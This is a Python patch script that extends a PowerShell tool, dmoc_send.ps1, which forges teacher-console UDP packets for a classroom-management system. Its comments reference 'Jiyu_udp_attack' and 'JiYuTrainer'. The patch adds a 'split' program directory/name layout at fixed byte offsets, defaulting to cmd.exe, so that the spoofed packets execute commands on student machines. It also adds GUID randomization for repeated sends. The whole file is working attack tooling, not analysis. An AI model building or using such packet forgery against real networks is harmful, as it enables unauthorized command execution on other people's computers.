#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Add the exec-layout variants (JiYuTrainer split dir/name vs Jiyu_udp_attack
args-only) to src/dmoc_send.ps1, then rewrite UTF-8 with BOM + CRLF."""
import sys
from pathlib import Path

SRC = Path(__file__).resolve().parent.parent / "src"
PS1 = SRC / "dmoc_send.ps1"

P_PARAMS = """    [string] $LogPath   = '',
    [ValidateSet('args','split')]
    [string] $ExecLayout = 'args',
    [string] $ProgramDir  = 'C:\\Windows\\system32\\',
    [string] $ProgramName = 'cmd.exe'
)"""
OLD_PARAMS = """    [string] $LogPath   = ''
)"""

NEW_FUNC_HEAD = """function New-DmocPacket {
    param(
        [ValidateSet('msg','exec')][string] $Kind,
        [string] $Text,
        [string] $TeacherAddress,
        [ValidateSet('args','split')][string] $Layout = 'args',
        [string] $Dir  = 'C:\\Windows\\system32\\',
        [string] $Name = 'cmd.exe',
        [switch] $RandomizeGuid
    )"""
OLD_FUNC_HEAD = """function New-DmocPacket {
    param(
        [ValidateSet('msg','exec')][string] $Kind,
        [string] $Text,
        [string] $TeacherAddress,
        [switch] $RandomizeGuid
    )"""

NEW_SPLIT_BLOCK = """    # exec layout 'split': JiYuTrainer (JyUdpAttack.h) keeps the program
    # directory at 0x3C and the program name at 0x6C instead of one full path.
    # Every byte between 0x3C and the command field is zero in both templates,
    # so the block is cleared before the two fields are written.
    if ($Kind -eq 'exec' -and $Layout -eq 'split') {
        for ($i = $script:OFF_EXEC_PATH; $i -lt $script:OFF_EXEC_STR; $i++) { $bytes[$i] = 0 }
        $db = [System.Text.Encoding]::Unicode.GetBytes($Dir)
        if (($script:OFF_EXEC_DIR + $db.Length + 2) -gt $script:OFF_EXEC_NAME) {
            throw "ProgramDir too long: $Dir"
        }
        [Array]::Copy($db, 0, $bytes, $script:OFF_EXEC_DIR, $db.Length)
        $nb = [System.Text.Encoding]::Unicode.GetBytes($Name)
        if (($script:OFF_EXEC_NAME + $nb.Length + 2) -gt $script:OFF_EXEC_STR) {
            throw "ProgramName too long: $Name"
        }
        [Array]::Copy($nb, 0, $bytes, $script:OFF_EXEC_NAME, $nb.Length)
    }

"""
OLD_SPLIT_ANCHOR = """    $encoded = [System.Text.Encoding]::Unicode.GetBytes($Text)"""

CONST_BLOCK = """$script:EXEC_STR_ROOM  = 314     # 578 .. 891  next non-zero byte is at 892"""
NEW_CONST_BLOCK = """$script:EXEC_STR_ROOM  = 314     # 578 .. 891  next non-zero byte is at 892
$script:OFF_EXEC_PATH  = 60      # 0x3C  template: C:\\Windows\\system32\\cmd.exe
$script:OFF_EXEC_DIR   = 60      # 0x3C  split layout: program directory
$script:OFF_EXEC_NAME  = 108     # 0x6C  split layout: program name"""

MAIN_CALL_OLD = """$packet = New-DmocPacket -Kind $Mode -Text $text -TeacherAddress $TeacherIp -RandomizeGuid:$NewGuid"""
MAIN_CALL_NEW = """$packet = New-DmocPacket -Kind $Mode -Text $text -TeacherAddress $TeacherIp -Layout $ExecLayout -Dir $ProgramDir -Name $ProgramName -RandomizeGuid:$NewGuid"""

REPEAT_CALL_OLD = """            $packet = New-DmocPacket -Kind $Mode -Text $text -TeacherAddress $TeacherIp -RandomizeGuid"""
REPEAT_CALL_NEW = """            $packet = New-DmocPacket -Kind $Mode -Text $text -TeacherAddress $TeacherIp -Layout $ExecLayout -Dir $ProgramDir -Name $ProgramName -RandomizeGuid"""

PRINT_ANCHOR = """if ($Mode -eq 'exec') { Write-Host ("Command    : {0}" -f $Command) } else { Write-Host ("Message    : {0}" -f $Message) }"""
PRINT_NEW = """if ($Mode -eq 'exec') {
    Write-Host ("Command    : {0}" -f $Command)
    if ($ExecLayout -eq 'split') { Write-Host ("ExecLayout : split  dir='{0}' name='{1}'" -f $ProgramDir, $ProgramName) }
    else { Write-Host ("ExecLayout : args   (template path field kept: C:\\Windows\\system32\\cmd.exe)") }
} else { Write-Host ("Message    : {0}" -f $Message) }"""


def patch(text):
    def sub(old, new, what):
        if old not in text:
            raise SystemExit("anchor not found: " + what)
        return text.replace(old, new, 1)

    text = sub(OLD_PARAMS, P_PARAMS, "param block")
    text = sub(CONST_BLOCK, NEW_CONST_BLOCK, "const block")
    text = sub(OLD_FUNC_HEAD, NEW_FUNC_HEAD, "New-DmocPacket head")
    text = sub(OLD_SPLIT_ANCHOR, NEW_SPLIT_BLOCK + OLD_SPLIT_ANCHOR, "split block")
    text = sub(MAIN_CALL_OLD, MAIN_CALL_NEW, "main call")
    text = sub(REPEAT_CALL_OLD, REPEAT_CALL_NEW, "repeat call")
    text = sub(PRINT_ANCHOR, PRINT_NEW, "print")
    return text


def main():
    text = PS1.read_bytes().decode("utf-8-sig")
    text = text.replace("\r\n", "\n")
    text = patch(text)
    text = text.replace("\n", "\r\n")
    PS1.write_bytes(b"\xef\xbb\xbf" + text.encode("utf-8"))
    print("patched %s  bytes=%d" % (PS1, PS1.stat().st_size))
    return 0


if __name__ == "__main__":
    sys.exit(main())
